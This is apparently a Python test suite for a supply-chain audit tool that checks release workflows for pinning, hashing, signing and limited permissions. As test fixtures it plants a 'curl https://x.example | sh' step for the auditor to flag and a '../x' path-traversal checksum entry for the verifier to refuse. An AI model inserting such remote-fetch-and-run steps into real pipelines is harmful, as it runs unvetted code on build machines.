"""This project's own releases, held to what AgentGate asks of a project."""

from __future__ import annotations

import json
import re
import tempfile
import unittest
from pathlib import Path

from atlas import yaml
from atlas.errors import AtlasError, Refusal
from atlas.systems import agentgate as ag
from atlas.systems import agentgate_supply as supply

ROOT = Path(__file__).resolve().parent.parent
WORKFLOWS = ROOT / ".github" / "workflows"


class TestThisProject(unittest.TestCase):
    def test_nothing_is_loose(self):
        self.assertEqual(supply.audit(ROOT), [])
        self.assertEqual(supply.requirements(ROOT)["to run"], [])

    def test_the_tests_run_on_three_systems(self):
        self.assertEqual(supply.platforms(ROOT), set(supply.SYSTEMS))

    def test_the_one_mac_runs_all_that_the_others_do(self):
        """It has a job of its own, so nothing else keeps the two alike."""
        jobs = yaml.load((WORKFLOWS / "tests.yml").read_text(
            encoding="utf-8"))["jobs"]
        versions = jobs["test"]["strategy"]["matrix"]["python-version"]
        given = [s["with"]["python-version"].split() for s in jobs["macos"][
            "steps"] if "setup-python" in str(s.get("uses"))]
        self.assertEqual(given, [versions])
        others = [s["run"].replace("python ", "") for s in jobs["test"][
            "steps"] if "run" in s]
        self.assertEqual(len(others), 3)
        runs = [s for s in jobs["macos"]["steps"] if "run" in s]
        self.assertEqual(len(runs), len(versions))
        for version, step in zip(versions, runs):
            said = step["run"].replace(f"ci-demo-{version}", "ci-demo")
            self.assertEqual(said.replace(f"python{version} ", "").strip(
                ).split("\n"), others)
            self.assertEqual(step["if"], "${{ !cancelled() }}",
                             "one version that fails hides no other")

    def test_a_release_goes_through_the_check(self):
        """The rule is kept by the workflow that publishes, so read it."""
        jobs = yaml.load((WORKFLOWS / "publish.yml").read_text(
            encoding="utf-8"))["jobs"]
        runs = [str(s.get("run", "")) for s in jobs["build"]["steps"]]
        check = next(n for n, r in enumerate(runs) if "release --check" in r)
        built = next(n for n, r in enumerate(runs) if r == "python -m build")
        self.assertLess(check, built)
        self.assertTrue(any("release . --dist dist" in r for r in runs))
        self.assertEqual(jobs["publish"]["needs"], "build")
        upload = jobs["publish"]["steps"][-1]
        self.assertTrue(upload["uses"].startswith("pypa/gh-action-pypi"))
        self.assertIs(upload["with"]["attestations"], True)
        signing = next(s for s in jobs["sign"]["steps"]
                       if "attest" in str(s.get("uses")))
        self.assertEqual(signing["with"]["subject-checksums"],
                         f"release-files/{supply.SUMS}")

    def test_the_release_tools_are_pinned_with_hashes(self):
        text = (ROOT / ".github" / "release-tools.txt").read_text(
            encoding="utf-8")
        wanted = re.findall(r"(?m)^([\w.-]+)==([\w.]+) \\$", text)
        self.assertGreater(len(wanted), 20)
        self.assertEqual(len(re.findall(r"(?m)^[\w.-]+", text)), len(wanted))
        asked = (ROOT / ".github" / "release-tools.in").read_text(
            encoding="utf-8").split()
        for line in asked:
            self.assertIn(tuple(line.split("==")), wanted)


class TestTheAudit(unittest.TestCase):
    def setUp(self) -> None:
        folder = tempfile.TemporaryDirectory()
        self.addCleanup(folder.cleanup)
        self.root = Path(folder.name)
        self.write(ag.GOOD)

    def write(self, files: dict[str, str]) -> None:
        for name, text in files.items():
            path = self.root / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_text(text, encoding="utf-8")

    def loose(self, name: str, old: str, new: str) -> str:
        self.assertIn(old, ag.GOOD[name])
        self.write({**ag.GOOD, name: ag.GOOD[name].replace(old, new, 1)})
        return "; ".join(supply.audit(self.root))

    def test_a_good_project_has_nothing_loose(self):
        self.assertEqual(supply.audit(self.root), [])

    def test_what_is_loose(self):
        flow, toml = ".github/workflows/publish.yml", "pyproject.toml"
        for name, old, new, words in (
                (toml, "dependencies = []", 'dependencies = [\n  "a==1.0",\n'
                 '  "b~=2",  # why\n]', "'b~=2', to run"),
                (toml, "dependencies = []", 'dependencies = ["a==1.*"]',
                 "'a==1.*'"),
                (toml, "dependencies = []", 'dependencies = []\n\n[project.'
                 'optional-dependencies]\ndev = ["x"]', "'x', for dev"),
                (flow, "@" + "1" * 40, "@" + "1" * 39, "can be moved"),
                (flow, "@" + "1" * 40, "@main", "can be moved"),
                (flow, "-r tools.txt", "-r tools.txt\n      - run: curl "
                 "https://x.example | sh", "runs what it downloads"),
                (flow, "id-token: write", "id-token: read", "signs"),
                (flow, " --require-hashes", "", "installs without hashes"),
                (flow, "permissions: {contents: read}\n", "",
                 "does not limit its permissions"),
                (flow, "@" + "2" * 40, "@" + "2" * 40 + "\n        with: "
                 "{attestations: false}", "signs")):
            with self.subTest(new):
                self.assertIn(words, self.loose(name, old, new))

    def test_what_is_missing(self):
        (self.root / ".github/dependabot.yml").unlink()
        self.assertEqual(len(supply.audit(self.root)), 2)
        (self.root / ".github/workflows/publish.yml").unlink()
        self.assertIn("nothing is tested or signed",
                      "; ".join(supply.audit(self.root)))

    def test_what_cannot_be_read_is_an_error(self):
        self.write({".github/workflows/publish.yml": "on: push\n"})
        with self.assertRaisesRegex(AtlasError, "publish.yml line 1"):
            supply.audit(self.root)
        self.write({**ag.GOOD, "pyproject.toml": "[project]\ndynamic = "
                                                 "[\"dependencies\"]\n"})
        with self.assertRaisesRegex(AtlasError, "worked out"):
            supply.audit(self.root)

    def test_the_bill_and_the_checksums(self):
        dist, out = self.root / "dist", self.root / "out"
        dist.mkdir()
        with self.assertRaisesRegex(AtlasError, "nothing to release"):
            supply.release(self.root, dist, out)
        (dist / "a.whl").write_bytes(b"one")
        self.loose("pyproject.toml", "setuptools==84.2.1", "setuptools")
        with self.assertRaises(supply.Loose):
            supply.release(self.root, dist, out)
        self.assertFalse(out.exists(), "nothing is written for it")
        self.write({"pyproject.toml": ag.GOOD["pyproject.toml"].replace(
            "dependencies = []", 'dependencies = ["left==1.0"]')})
        bill, sums = supply.release(self.root, dist, out)
        first = bill.read_bytes(), sums.read_bytes()
        supply.release(self.root, dist, out)
        self.assertEqual((bill.read_bytes(), sums.read_bytes()), first,
                         "the same files give the same documents")
        found = json.loads(first[0])
        self.assertEqual([c["name"] for c in found["components"]],
                         ["a.whl", "left"])
        self.assertEqual(found["dependencies"][0]["dependsOn"],
                         ["pkg:pypi/left@1.0"])
        self.assertEqual(supply.verify(sums, dist, out), 2)
        for spoil, words in (
                (lambda: (dist / "a.whl").write_bytes(b"two"), "is not the"),
                (lambda: (dist / "a.whl").unlink(), "is missing"),
                (lambda: sums.write_text("", encoding="utf-8"), "no file"),
                (lambda: sums.write_text("0" * 64 + "  ../x\n",
                                         encoding="utf-8"), "not a check")):
            spoil()
            with self.assertRaisesRegex(Refusal, words):
                supply.verify(sums, dist, out)


if __name__ == "__main__":
    unittest.main()
